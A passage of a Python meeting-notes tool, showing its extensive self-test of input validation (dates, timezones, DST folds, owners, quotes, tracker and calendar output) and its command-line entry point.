        )
        _expect(
            "no calendar component" in empty_reason,
            f"parse_ics rejected an empty calendar for the wrong reason: {empty_reason}",
        )
        # a calendar file left by an earlier run of this meeting does not survive a
        # corrected re-run that no longer carries any date
        stale = ndout / ndres["follow_up"].name.replace("-follow-up.md", "-follow-ups.ics")
        stale.write_text("BEGIN:VCALENDAR\r\nEND:VCALENDAR\r\n", encoding="utf-8")
        emit(ndfx, ndout, tmp / "no-dates-tracker.csv", overwrite=True)
        _expect(
            not stale.exists(),
            "a stale calendar file survived a re-run of the same meeting that has no dates",
        )

        # 6. loud failures - every one of these was an exit-0 silent success
        no_quote = copy.deepcopy(FIXTURE)
        no_quote["commitments"][0]["quote"] = ""
        _expect_rejects(no_quote, "carries no quote", "a commitment with no quote", tmp)

        bad_date = copy.deepcopy(FIXTURE)
        bad_date["commitments"][0]["due"] = "03/04/2026"
        _expect_rejects(bad_date, "ambiguous", "an ambiguous numeric date", tmp)

        # the script must never complete a partial date, and never from today
        for val, label in (
            ("August 2026", "a month with no day"),
            ("Tuesday", "a weekday with no date"),
            ("2026", "a year on its own"),
            ("-1", "a negative number as a date"),
            ("March 4", "a day and month with no year"),
            ("4 August", "a day and month, other order"),
            ("next Tuesdayish", "an unparseable date"),
        ):
            _expect_bad_date(val, label, tmp)

        far = copy.deepcopy(FIXTURE)
        far["commitments"][0]["due"] = "9999-12-31"
        _expect_rejects(far, "outside 1900-01-01..2100-12-31", "a year outside the bounds", tmp)

        stray = copy.deepcopy(FIXTURE)
        stray["action_items"] = stray.pop("commitments")
        _expect_rejects(stray, "unknown top-level key", "commitments misspelled as action_items", tmp)

        typo = copy.deepcopy(FIXTURE)
        typo["commitmnets"] = typo.pop("commitments")
        _expect_rejects(typo, "unknown top-level key", "commitments misspelled as commitmnets", tmp)

        # The same near-miss one level down, where only .get() was looking. Each of
        # these used to be read as the field simply being absent: 'due_date' printed
        # [NO DATE AGREED] over a deadline the room agreed and emitted no calendar
        # event, at exit 0. Three different sections, because the allowlist is
        # per-section and a fix for one of them is not a fix.
        due_typo = copy.deepcopy(FIXTURE)
        due_typo["commitments"][0]["due_date"] = due_typo["commitments"][0].pop("due")
        _expect_rejects(due_typo, "unknown key", "due misspelled as due_date", tmp)

        hold_typo = copy.deepcopy(FIXTURE)
        hold_typo["holds"][0]["duration"] = hold_typo["holds"][0].pop("duration_minutes")
        _expect_rejects(hold_typo, "unknown key", "duration_minutes misspelled as duration", tmp)

        pos_typo = copy.deepcopy(FIXTURE)
        pos_typo["disagreements"][0]["positions"][0]["stanze"] = "held"
        _expect_rejects(pos_typo, "unknown key", "stance misspelled inside a position", tmp)

        # Extraction keys are not all strings: YAML 1.1 resolves a bare `yes:`,
        # `no:`, `on:` or `off:` key to a bool and a bare `1:` to an int, and a
        # bare date key to a date. Sorting that alongside a misspelled string key
        # raised TypeError, which the top-level handler reported as "internal
        # failure ... this is a bug" at exit 2 - over what is an ordinary
        # misspelled key, documented at exit 1. Every level that checks an
        # allowlist is exercised, because each one used to sort its own set.
        def _mixed(level: str) -> dict:
            p = copy.deepcopy(FIXTURE)
            target = {
                "top level": p,
                "inside meeting": p["meeting"],
                "in a list item": p["commitments"][0],
                "in a position": p["disagreements"][0]["positions"][0],
            }[level]
            target[True] = 1
            target["zzz"] = 1
            return p

        for label in ("top level", "inside meeting", "in a list item", "in a position"):
            payload = _mixed(label)
            try:
                validate(payload)
            except Fail as exc:
                _expect(
                    "unknown" in exc.reason.lower() and exc.code == 1,
                    f"a non-string key {label} was rejected for the wrong reason "
                    f"(exit {exc.code}): {exc.reason}",
                )
            except Exception as exc:  # noqa: BLE001 - the point of the case
                raise Fail(
                    f"verify failed: a non-string key {label} raised "
                    f"{type(exc).__name__}: {exc} instead of a named rejection. YAML keys are "
                    "not all strings, and an unhandled sort turns a misspelled key into an "
                    "'internal failure' at exit 2.",
                    3,
                )
            else:
                raise Fail(f"verify failed: a non-string key {label} was accepted", 3)

        for parts, label in (
            (5, "participants as an integer"),
            ("A. Rowan, B. Iyer", "participants as one comma-joined string"),
        ):
            bad_p = copy.deepcopy(FIXTURE)
            bad_p["meeting"]["participants"] = parts
            _expect_rejects(bad_p, "must be a list of names", label, tmp)

        # Only dicts and lists were rejected as elements, so ["A. Rowan", 5, true]
        # passed and the document being sent opened "Present: A. Rowan, 5, True".
        mixed_p = copy.deepcopy(FIXTURE)
        mixed_p["meeting"]["participants"] = ["A. Rowan", 5, True]
        _expect_rejects(
            mixed_p, "must be a non-empty name", "participants with a number in the list", tmp
        )

        dur_bool = copy.deepcopy(FIXTURE)
        dur_bool["holds"][0]["duration_minutes"] = True
        _expect_rejects(dur_bool, "positive whole number of minutes", "duration_minutes: true", tmp)

        gap = copy.deepcopy(FIXTURE)
        gap["holds"][0]["date"] = "2026-03-08"
        gap["holds"][0]["time"] = "02:30"
        _expect_rejects(gap, "does not exist", "a hold in the spring-forward gap", tmp)

        # The autumn fold is the other half of the same transition and needs the
        # opposite answer. 01:30 on the day the clocks go back happens twice, an
        # hour apart; it was rejected as a time that "does not exist", which sent
        # the author looking for a fault in a time the room really did agree.
        fold_amb = copy.deepcopy(FIXTURE)
        fold_amb["holds"][0]["date"] = "2026-11-01"
        fold_amb["holds"][0]["time"] = "01:30"
        _expect_rejects(fold_amb, "happens twice", "a hold in the autumn fold", tmp)
        _expect_rejects(
            fold_amb, "dst_occurrence", "an ambiguous hold is told how to say which", tmp
        )
        for which, expected in (("first", "20261101T053000Z"), ("second", "20261101T063000Z")):
            amb = copy.deepcopy(fold_amb)
            amb["holds"][0]["dst_occurrence"] = which
            amb_fx = tmp / f"ambiguous-{which}.json"
            amb_fx.write_text(json.dumps(amb), encoding="utf-8")
            amb_res = emit(amb_fx, tmp / f"ambiguous-{which}-out", tmp / f"ambiguous-{which}.csv")
            with amb_res["ics"].open("r", encoding="utf-8", newline="") as fh:
                amb_starts = [e["DTSTART"] for e in parse_ics(fh.read()) if "DTSTART" in e]
            _expect(
                amb_starts == [expected],
                f"dst_occurrence '{which}' put the repeated hour at {amb_starts}, expected "
                f"['{expected}'] - the two occurrences are a real hour apart",
            )
        bad_occ = copy.deepcopy(fold_amb)
        bad_occ["holds"][0]["dst_occurrence"] = "either"
        _expect_rejects(bad_occ, "must be 'first' or 'second'", "an invented dst_occurrence", tmp)

        empty = {"meeting": FIXTURE["meeting"]}
        _expect_rejects(empty, "extraction is empty", "an empty extraction", tmp)

        thin_dis = copy.deepcopy(FIXTURE)
        thin_dis["disagreements"][0]["positions"] = thin_dis["disagreements"][0]["positions"][:1]
        _expect_rejects(thin_dis, "at least two positions", "a one-sided disagreement", tmp)

        bad_tracker = tmp / "wrong-tracker.csv"
        bad_tracker.write_text("task,owner,when\nsomething,someone,soon\n", encoding="utf-8")
        _expect_rejects(FIXTURE, "tracker columns do not match", "a mismatched tracker", tmp, bad_tracker)
        _expect(
            bad_tracker.read_text(encoding="utf-8") == "task,owner,when\nsomething,someone,soon\n",
            "a mismatched tracker was modified; it must be left untouched",
        )

        bad_tz = copy.deepcopy(FIXTURE)
        bad_tz["meeting"]["timezone"] = "EST5EDT-ish"
        _expect_rejects(bad_tz, "not a recognised IANA zone", "an unknown timezone", tmp)

        dup = tmp / "dupkey.json"
        dup.write_text(
            '{"meeting":{"title":"T","date":"2026-08-04"},'
            '"commitments":[{"what":"A","quote":"a"}],'
            '"commitments":[{"what":"B","quote":"b"}]}',
            encoding="utf-8",
        )
        try:
            emit(dup, tmp / "dup-out", tmp / "dup.csv")
            raise Fail("verify failed: a duplicated JSON key was accepted last-wins", 3)
        except Fail as exc:
            if "twice in the same object" not in exc.reason:
                raise

        deep = tmp / "deep.json"
        deep.write_text('{"meeting":' + "[" * 3000 + "]" * 3000 + "}", encoding="utf-8")
        err_code = main([str(deep), "--out", str(tmp / "deep-out"), "--tracker", str(tmp / "deep.csv")])
        _expect(err_code in (1, 2), f"a 3000-deep JSON document exited {err_code}, not 1 or 2")
        _expect(
            not (tmp / "deep.csv").exists(),
            "a rejected deep document still created a tracker",
        )

        # 7. two meetings with the same date and title do not overwrite each other
        uni = copy.deepcopy(FIXTURE)
        uni["meeting"]["title"] = "四半期業績レビュー"
        u1 = tmp / "uni1.json"
        u1.write_text(json.dumps(uni), encoding="utf-8")
        uout = tmp / "uni-out"
        ru1 = emit(u1, uout, tmp / "uni.csv")
        _expect(
            "meeting-" in ru1["follow_up"].name and ru1["follow_up"].name != "2026-08-04-meeting-follow-up.md",
            f"a non-Latin title collapsed to the shared 'meeting' slug: {ru1['follow_up'].name}",
        )
        uni2 = copy.deepcopy(uni)
        uni2["meeting"]["title"] = "Совет директоров"
        u2 = tmp / "uni2.json"
        u2.write_text(json.dumps(uni2), encoding="utf-8")
        ru2 = emit(u2, uout, tmp / "uni.csv")
        _expect(
            ru2["follow_up"].name != ru1["follow_up"].name,
            "two different non-Latin titles produced the same filename",
        )
        _expect(ru1["follow_up"].exists(), "the first non-Latin meeting was overwritten")
        first_bytes = ru1["follow_up"].read_bytes()
        clash = copy.deepcopy(uni)
        clash["decided"][0]["decision"] = "A completely different meeting, same title and date."
        cfx = tmp / "clash.json"
        cfx.write_text(json.dumps(clash), encoding="utf-8")
        try:
            emit(cfx, uout, tmp / "uni.csv")
            raise Fail(
                "verify failed: a second meeting with the same date and title overwrote the first", 3
            )
        except Fail as exc:
            _expect("already exist" in exc.reason, f"clash rejection reason is wrong: {exc.reason}")
            _expect(exc.code == 2, f"a filename clash exited {exc.code}, expected 2")
        _expect(
            ru1["follow_up"].read_bytes() == first_bytes,
            "the first meeting's follow-up was modified by the clashing second run",
        )
        _expect(
            emit(cfx, uout, tmp / "uni.csv", overwrite=True)["follow_up"].exists(),
            "--overwrite did not allow a deliberate regeneration",
        )

        # 9. A hold with a time and no stated timezone. Nothing in the ordinary
        # flow asks anyone for a zone, and the silent UTC default put a 14:00
        # hold agreed in London into everybody's calendar at 15:00, at exit 0.
        # That is the silent-wrong-date class this whole script exists to stop.
        no_tz = copy.deepcopy(FIXTURE)
        del no_tz["meeting"]["timezone"]
        _expect_rejects(no_tz, "meeting.timezone", "a timed hold with no timezone", tmp)
        _expect_rejects(
            no_tz, '"timezone": "UTC"', "a timed hold is told how to answer", tmp
        )
        null_tz = copy.deepcopy(FIXTURE)
        null_tz["meeting"]["timezone"] = None
        _expect_rejects(null_tz, "meeting.timezone", "a timed hold with a null timezone", tmp)
        # ...and the two ways of having answered it both still run. An all-day
        # hold does not depend on a zone at all, and a meeting really held in UTC
        # says so. A check that stopped either would be refusing correct work.
        allday_no_tz = copy.deepcopy(no_tz)
        for _h in allday_no_tz["holds"]:
            _h.pop("time", None)
        antfx = tmp / "allday-no-tz.json"
        antfx.write_text(json.dumps(allday_no_tz), encoding="utf-8")
        emit(antfx, tmp / "allday-no-tz-out", tmp / "allday-no-tz.csv")
        utc_tz = copy.deepcopy(no_tz)
        utc_tz["meeting"]["timezone"] = "UTC"
        utfx = tmp / "utc-tz.json"
        utfx.write_text(json.dumps(utc_tz), encoding="utf-8")
        ures = emit(utfx, tmp / "utc-tz-out", tmp / "utc-tz.csv")
        with ures["ics"].open("r", encoding="utf-8", newline="") as fh:
            ustarts = [e["DTSTART"] for e in parse_ics(fh.read()) if "DTSTART" in e]
        _expect(
            ustarts == ["20260812T140000Z"],
            f"an explicit UTC timezone did not emit the wall time as UTC: {ustarts}",
        )

        # 10. "Every owner is a name someone said aloud" was a documented
        # requirement that nothing checked: owner "Support lead" ran to exit 0 and
        # printed a job title into the follow-up, the Dates line, the decisions
        # table and the tracker, under a header reading "Nothing has been
        # inferred". The two halves get different answers, because a validator
        # that refused "Legal will review the MSA" would block ordinary correct
        # work, and one people stop running protects nobody.
        for who, label in (
            ("Someone", "owner as an indefinite pronoun"),
            ("TBD", "owner as TBD"),
            ("whoever picks it up", "owner as an indefinite phrase"),
            (NO_OWNER, "owner as the script's own no-owner marker"),
        ):
            ph = copy.deepcopy(FIXTURE)
            ph["commitments"][0]["owner"] = who
            _expect_rejects(ph, "names nobody", label, tmp)
            _expect_rejects(ph, "Leave 'owner' out", f"{label} is told how to recover", tmp)

        # A role is accepted, because it may be exactly what the room said - and
        # then said so in every artifact, because a role cannot reply to a
        # follow-up and nobody has accepted the work.
        role = copy.deepcopy(FIXTURE)
        role["commitments"][0]["owner"] = "Support lead"
        rfx = tmp / "role-owner.json"
        rfx.write_text(json.dumps(role), encoding="utf-8")
        rres = emit(rfx, tmp / "role-out", tmp / "role-tracker.csv")
        rfollow = rres["follow_up"].read_text(encoding="utf-8")
        rrec = rres["decisions"].read_text(encoding="utf-8")
        _expect(
            "Owner recorded as a role, not a person named in the meeting" in rfollow,
            "a role owner is presented in the follow-up as though a person had taken it on",
        )
        _expect(
            "owner given as a role, not a person: Support lead" in rrec,
            "a role owner is not in the decisions record's exceptions block",
        )
        with (tmp / "role-tracker.csv").open(encoding="utf-8", newline="") as fh:
            rtrack = {r["commitment"]: r for r in csv.DictReader(fh)}
        _expect(
            "ROLE-OWNER" in rtrack["Send the redlined 12-month vendor term sheet to the group"]["flags"],
            "a role owner is not flagged ROLE-OWNER in the tracker",
        )
        _expect(rres["role_owners"] == 1, "the run did not report the role owner")
        _expect_tables_well_formed(rrec, "decisions record with a role owner")

        # The direction that matters more: every one of these is a legitimate
        # owner and must come through as a person, unrejected and unflagged.
        # Occupational surnames are the trap - Baker, Chase, Grant, Marshall,
        # Head, Chief, Lead, Chair and Partner are all real names, and a flag on
        # one asks a room to re-name someone it already named.
        for who in (
            "B. Iyer", "Priya Raman", "Dr. Sarah Chen", "Jean-Luc Picard",
            "Ana Ruiz-Vega", "van der Berg", "J. O'Neill", "\u7530\u4e2d",
            "\u0412\u043b\u0430\u0434\u0438\u043c\u0438\u0440 \u041f\u0435\u0442\u0440\u043e\u0432",
            "Baker", "Cook", "Carpenter", "Marshall", "Chase", "Grant", "Bishop",
            "Butler", "Porter", "Shepherd", "Mason", "Steward", "Ward", "Dean",
            "Head", "Chief", "Lead", "Chair", "Partner", "AR",
            "Dana Okafor (support lead)", "Priya Raman, Head of Legal",
            "B. Iyer, as chair", "Ellie and Tom", "the Steering Group",
        ):
            _expect(
                owner_shape(who) == "person",
                f"a legitimate owner was not read as a person: {who!r} -> {owner_shape(who)}",
            )
        for who in ("Support lead", "the design team", "Legal", "Ops", "the board", "Product manager"):
            _expect(
                owner_shape(who) == "role",
                f"a role owner was not recognised as one: {who!r} -> {owner_shape(who)}",
            )
        # The spelled-out forms of TBD. A model writing up notes reaches for these
        # as readily as the abbreviation, and each one written into the owner
        # column makes an unassigned item look assigned and clears the NO-OWNER
        # flag - the same failure "TBD" is rejected for.
        for who in (
            "to be decided", "To be confirmed", "TO BE DETERMINED", "to be assigned",
            "to be named", "to be agreed",
        ):
            _expect(
                owner_shape(who) == "placeholder",
                f"a spelled-out placeholder owner was not caught: {who!r} -> {owner_shape(who)}",
            )
        # A consent answer about a session that was not recorded is not rejected -
        # it may be a truthful answer - but the run says the field is not printed,
        # rather than leaving the silence to be read as acceptance.
        nc = copy.deepcopy(FIXTURE)
        nc["meeting"]["recorded"] = False
        nc["meeting"]["consent_confirmed"] = True
        ncfx = tmp / "not-recorded-consent.json"
        ncfx.write_text(json.dumps(nc), encoding="utf-8")
        ncerr = io.StringIO()
        with redirect_stderr(ncerr):
            ncres = emit(ncfx, tmp / "not-recorded-out", tmp / "not-recorded-tracker.csv")
        _expect(
            "consent_confirmed is set but meeting.recorded is false" in ncerr.getvalue(),
            "consent_confirmed on an unrecorded meeting was ignored with nothing said",
        )
        ncrec = ncres["decisions"].read_text(encoding="utf-8")
        _expect(
            "Meeting was recorded: no / not stated" in ncrec
            and "recording consent confirmed" not in ncrec,
            "a meeting that was not recorded printed a consent line anyway",
        )

        # 11. A spoken period that is not a date. "Park mobile until Q4" used to
        # render as "no return date set" with Q4 surviving only inside the quote
        # in the decisions record - and quotes stay out of the message, so the
        # person reading the sendable file learned less than the room said.
        tf = copy.deepcopy(FIXTURE)
        tf["deferred"][0]["until"] = None
        tf["deferred"][0]["timeframe"] = "Q4"
        tf["commitments"][3]["timeframe"] = "end of the sprint"   # already had no date
        tffx = tmp / "timeframe.json"
        tffx.write_text(json.dumps(tf), encoding="utf-8")
        tfres = emit(tffx, tmp / "timeframe-out", tmp / "timeframe-tracker.csv")
        tffollow = tfres["follow_up"].read_text(encoding="utf-8")
        tfrec = tfres["decisions"].read_text(encoding="utf-8")
        _expect(
            "no return date set; stated as Q4, which is not a date" in tffollow,
            "a deferred item's spoken timeframe did not reach the message that gets sent",
        )
        _expect(
            "stated as end of the sprint, which is not a date" in tffollow,
            "a commitment's spoken timeframe did not reach the message that gets sent",
        )
        _expect(
            f"{NO_DATE} - stated as Q4" in tfrec and f"{NO_DATE} - stated as end of the sprint" in tfrec,
            "a spoken timeframe is not shown next to the missing date in the decisions record",
        )
        _expect_tables_well_formed(tfrec, "decisions record with a spoken timeframe")
        with (tmp / "timeframe-tracker.csv").open(encoding="utf-8", newline="") as fh:
            tfrows = list(csv.DictReader(fh))
        _expect(
            all(r["due_date"] in (NO_DATE,) or _ISO.match(r["due_date"]) for r in tfrows),
            "a spoken timeframe leaked into the tracker's due_date column, which must stay "
            "a sortable date or the flag",
        )
        _expect(
            tfres["events"] == len([e for e in tfrows if _ISO.match(e["due_date"])]) + 2,
            "a spoken timeframe produced a calendar event; only a date may",
        )
        # A date written into `timeframe` would print as a deadline under a line
        # saying none was agreed, with none of the bounds checking a date gets.
        for value, label in (
            ("2026-09-18", "an ISO date hidden in timeframe"),
            ("08/11/2026", "an ambiguous date hidden in timeframe"),
        ):
            hidden = copy.deepcopy(FIXTURE)
            hidden["commitments"][3]["timeframe"] = value
            _expect_rejects(hidden, "is a date", label, tmp)
        # ...but a period that merely contains a year is exactly what the field is
        # for, and must not be caught by it.
        month_tf = copy.deepcopy(FIXTURE)
        month_tf["commitments"][3]["timeframe"] = "August 2026, after the audit"
        mtfx = tmp / "month-timeframe.json"
        mtfx.write_text(json.dumps(month_tf), encoding="utf-8")
        emit(mtfx, tmp / "month-timeframe-out", tmp / "month-timeframe.csv")
        # Both a date and a timeframe: the date governs, and the run says so
        # rather than printing two different answers about one deadline.
        both_tf = copy.deepcopy(FIXTURE)
        both_tf["commitments"][0]["timeframe"] = "end of next week"
        btfx = tmp / "both-timeframe.json"
        btfx.write_text(json.dumps(both_tf), encoding="utf-8")
        btres = emit(btfx, tmp / "both-timeframe-out", tmp / "both-timeframe.csv")
        _expect(
            "end of next week" not in btres["follow_up"].read_text(encoding="utf-8"),
            "a commitment with both a date and a timeframe printed both",
        )

        # 12. A quote marked [paraphrase] is the note-taker's wording. Rough notes
        # are a documented first-class input and almost never contain verbatim
        # sentences, and the record printed "quoted below it. Nothing has been
        # inferred." over them with nothing marking which was which.
        para = copy.deepcopy(FIXTURE)
        para["meeting"]["source"] = "handwritten notes, typed up after"
        para["commitments"][0]["quote"] = (
            "I will get the redline out to everyone by Tuesday next week."
            ' [paraphrase - my notes, not his words]'
        )
        pafx = tmp / "paraphrase.json"
        pafx.write_text(json.dumps(para), encoding="utf-8")
        pares = emit(pafx, tmp / "paraphrase-out", tmp / "paraphrase-tracker.csv")
        parec = pares["decisions"].read_text(encoding="utf-8")
        _expect(
            "A quote marked [paraphrase] is the note-taker's wording" in parec,
            "a record built from paraphrased notes still claims every quote is verbatim",
        )
        _expect(
            "traces to a sentence spoken in the meeting, quoted below it. Nothing has "
            "been inferred." not in parec,
            "the unqualified verbatim claim survived a paraphrased quote",
        )
        _expect(
            "traces to a sentence spoken in the meeting, quoted below it. Nothing has "
            "been inferred." in rec,
            "a record with no paraphrase lost the unqualified verbatim claim",
        )
        _expect_tables_well_formed(parec, "decisions record with a paraphrased quote")

        # 8. property test over randomised extractions
        prop_runs = _property_test(tmp)

    _expect(
        "duration_minutes is ignored" in noise.getvalue(),
        "an all-day hold with a duration_minutes silently discarded it instead of saying so",
    )

    # Three defects that shipped together in one fix round, all in the default path: an
    # auto-transcript is the stated normal input, and "everyone volunteers an owner,
    # nobody sets a date" is the median meeting. Both produced a document that was wrong
    # about itself, which is the one thing a record sent to counsel cannot be.
    _expect(
        q('I can give you a analyst for it." [sic, auto-transcript]')
        == '"I can give you a analyst for it." [sic, auto-transcript]',
        "a [sic] mark is lifted outside the quotation marks, leaving no stray quote",
    )
    _expect(
        q('He said "roughly" twice.') == '"He said "roughly" twice."',
        "a quote with interior quotation marks and no [sic] is untouched",
    )
    _expect(
        q('She said "yes"') == '"She said "yes""',
        "a quote that ends on a quoted word keeps its own closing quotation mark",
    )
    _expect(
        q('...within the meaning of s.13 [as amended]') == '"...within the meaning of s.13 [as amended]"',
        "a trailing bracket that is not a [sic] stays inside the quotation marks",
    )
    _owned = json.loads(json.dumps(FIXTURE))
    for _c in _owned["commitments"]:
        _c["owner"] = "B. Iyer"
        for _k in ("due", "due_date", "by", "date"):
            _c.pop(_k, None)
    with tempfile.TemporaryDirectory() as _td, redirect_stderr(io.StringIO()):
        _p = Path(_td) / "owned.json"
        _p.write_text(json.dumps(_owned), encoding="utf-8")
        _r = emit(_p, Path(_td) / "out", None)
        _blk = _r["follow_up"].read_text(encoding="utf-8").split("## Commitments")[1].split("\n## ")[0]
    _expect(
        "two sections below" not in _blk and "'Owner named, no date agreed' below" in _blk
        and "Agreed with nobody named" not in _blk,
        "when only one exception section prints, the paragraph names that one section",
    )

    print("verify: OK")
    print("  4 artifacts written from the bundled fixture")
    print("  follow-up is real markdown: 9 H2 headings in order, blank-line separated")
    print("  4 tracker rows, every one carrying a quote")
    print("  2 exceptions held back: 1 with no owner, 1 with no date, neither filled in")
    print("  a named owner and a missing date are separate headings; ## Commitments always prints")
    print("  every table row in both artifacts is the width of its header, including a")
    print("    commitment flagged both NO-OWNER and NO-DATE, whose speaker survives")
    print("  the attribution prints on its own line: no decided_by is inlined mid-sentence")
    print("  a non-response is recorded as one, in fixed wording, under the dissent line")
    print("  an abstention is recorded as an abstention and does not count as a side")
    print("  1 disagreement recorded as unresolved with both positions quoted")
    print("  re-running unchanged: 0 added, 0 updated, 4 unchanged")
    print("  filling in the missing owner and date: 0 added, 2 updated in place, status preserved")
    print("  .ics parsed: 6 events, 5 all-day, 1 timed at 20260812T180000Z, UIDs stable")
    print("  .ics carries no meeting quote by default; both holds are OPAQUE, due dates TRANSPARENT")
    print("  a meeting with no dates writes no .ics at all, and says so in the follow-up:")
    print("    a VCALENDAR with no components is not valid RFC 5545, and parse_ics rejects one")
    print("  the repeated hour when the clocks go back is rejected as ambiguous rather than")
    print("    nonexistent; dst_occurrence first/second places it at 05:30Z or 06:30Z")
    print("  formula injection neutralised in every text tracker column")
    print("  a hold with a time and no stated timezone is rejected rather than silently")
    print("    written as UTC; an all-day hold and an explicit UTC still run")
    print("  a placeholder owner is rejected and told to leave the field out; a role owner")
    print("    is accepted, flagged ROLE-OWNER, and asked about in every artifact, while")
    print("    34 legitimate owners - occupational surnames included - stay people")
    print("  a spoken period reaches the message as 'stated as Q4, which is not a date',")
    print("    never the tracker's due_date column and never a calendar event")
    print("  a record built from paraphrased notes drops the unqualified verbatim claim")
    print(f"  {REJECTION_CASES} rejection cases each exited non-zero with a specific reason,")
    print("    and each asserted that no artifact was left behind; 8 more rejections are")
    print("    asserted separately - a duplicated key, a 3000-deep document, a filename")
    print("    clash, an empty VCALENDAR, and a non-string key at all four allowlist levels")
    print(f"  {prop_runs} randomised extractions: every run either exited 0 with all four")
    print("    artifacts, or exited 1/2 with an 'error: ' line and a byte-identical tracker")


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description="Emit the post-meeting artifacts from one structured extraction."
    )
    ap.add_argument("extraction", nargs="?", help="path to the extraction .json or .yaml")
    ap.add_argument("--out", default=".", help="output directory (default: current directory)")
    ap.add_argument(
        "--tracker",
        default=None,
        help="path to the running commitments tracker CSV (default: OUT/commitments-tracker.csv)",
    )
    ap.add_argument(
        "--ics-quotes",
        action="store_true",
        help="embed the verbatim quote and speaker in each calendar event description. "
        "OFF by default: an .ics is normally mailed to the whole distribution list "
        "and is the most forwarded file in the set.",
    )
    ap.add_argument(
        "--overwrite",
        action="store_true",
        help="allow overwriting artifacts that already exist for this date and title",
    )
    ap.add_argument("--schema", action="store_true", help="print a blank extraction skeleton and exit")
    ap.add_argument("--fixture", action="store_true", help="print the bundled worked-example extraction and exit")
    ap.add_argument("--verify", action="store_true", help="build the fixture, emit every artifact, assert correctness")
    args = ap.parse_args(argv)

    try:
        if args.verify:
            verify()
            return 0
        if args.fixture:
            print(json.dumps(FIXTURE, indent=2))
            return 0
        if args.schema:
            skeleton = {
                "meeting": {
                    "title": "",
                    "date": "YYYY-MM-DD",
                    "timezone": "America/New_York",
                    "participants": [],
                    "prepared_by": "",
                    "recorded": False,
                    "consent_confirmed": None,
                    "source": "",
                },
                "decided": [
                    {
                        "id": "D1",
                        "decision": "",
                        "decided_by": "",
                        "basis": "",
                        "quote": "",
                        "speaker": "",
                        "dissent": "",
                        "not_answered_by": [],
                    }
                ],
                "discussed": [{"topic": "", "summary": "", "quote": ""}],
                "deferred": [
                    {"item": "", "until": None, "timeframe": "", "reason": "", "quote": ""}
                ],
                "commitments": [
                    {
                        "what": "",
                        "owner": None,
                        "due": None,
                        "timeframe": "",
                        "quote": "",
                        "speaker": "",
                        "confidence": "stated",
                    }
                ],
                "open_questions": [{"question": "", "raised_by": "", "quote": ""}],
                "disagreements": [
                    {
                        "topic": "",
                        "positions": [
                            {"party": "", "position": "", "quote": "", "stance": "held"},
                            {"party": "", "position": "", "quote": "", "stance": "held"},
                        ],
                        "next_step": "",
                    }
                ],
                "holds": [
                    {
                        "title": "",
                        "date": "YYYY-MM-DD",
                        "time": None,
                        "duration_minutes": 30,
                        "note": "",
                        "dst_occurrence": None,
                    }
                ],
            }
            print(json.dumps(skeleton, indent=2))
            return 0

        if not args.extraction:
            ap.print_usage(sys.stderr)
            print("error: give an extraction file, or use --schema, --fixture or --verify", file=sys.stderr)
            return 2

        result = emit(
            Path(args.extraction).expanduser(),
            Path(args.out).expanduser().resolve(),
            Path(args.tracker).expanduser().resolve() if args.tracker else None,
            ics_quotes=args.ics_quotes,
            overwrite=args.overwrite,
        )
    except Fail as exc:
        print(f"error: {exc.reason}", file=sys.stderr)
        return exc.code
    except KeyboardInterrupt:
        print("error: interrupted", file=sys.stderr)
        return 2
    except RecursionError:
        print(
            "error: the extraction is nested too deeply to process. No artifacts were written.",
            file=sys.stderr,
        )
        return 2
    except Exception as exc:  # noqa: BLE001 - a raw traceback is never the contract
        print(
            f"error: internal failure ({type(exc).__name__}: {exc}). No artifacts were written. "
            "This is a bug; report the extraction that caused it.",
            file=sys.stderr,
        )
        return 2

    print(f"follow-up:  {result['follow_up']}")
    print(f"decisions:  {result['decisions']}")
    print(
        f"tracker:    {result['tracker']}  (+{result['added']} new, "
        f"{result['updated']} updated, {result['unchanged']} unchanged)"
    )
    if result["ics"] is not None:
        print(
            f"calendar:   {result['ics']}  ({result['events']} events, "
            + ("quotes embedded - check who receives it" if args.ics_quotes else "no quotes embedded")
            + ")"
        )
    else:
        print("calendar:   not written (no dates)")
    print(
        f"summary: {result['decided']} decided, {result['commitments']} commitments, "
        f"{result['exceptions']} with no owner, no date, or only a role, "
        f"{result['disagreements']} unresolved disagreements"
    )
    cs = result["m"]["commitments"]
    # Name the sections that actually printed, the way build_follow_up does.
    # A hardcoded pair made this note wrong about the follow-up in the commonest
    # case the skill handles - everyone volunteers an owner, nobody sets a date -
    # where only one of the two sections exists.
    where = [
        label
        for label, present in (
            (
                "'Owner named, no date agreed'",
                any(c["_owner"] != NO_OWNER and c["_due"] is None for c in cs),
            ),
            ("'Agreed with nobody named'", any(c["_owner"] == NO_OWNER for c in cs)),
        )
        if present
    ]
    if where:
        print(
            "note: items with no owner or no date were NOT filled in. They are under "
            + " and ".join(where)
            + " in the follow-up; ask the room, do not assign."
        )
    if result["role_owners"]:
        roles = sorted({c["_owner"] for c in cs if c["_role_owner"]})
        n = result["role_owners"]
        print(
            f"note: {n} commitment{' names' if n == 1 else 's name'} a role rather than a person "
            f"({', '.join(roles)}), flagged ROLE-OWNER in the tracker. A role cannot reply "
            "to a follow-up, so the note asks who specifically holds each one. Ask the "
            "room; do not pick a name yourself."
        )
    if result["events"] == 0:
        print(
            "note: no date was spoken in this meeting, so no calendar file was written - "
            "a calendar file with no events in it is not a valid one and will not import. "
            "The three files above are the whole deliverable for this meeting. That is the "
            "expected result, not a failure. Do not report a calendar file."
        )
    return 0


if __name__ == "__main__":
    sys.exit(main())
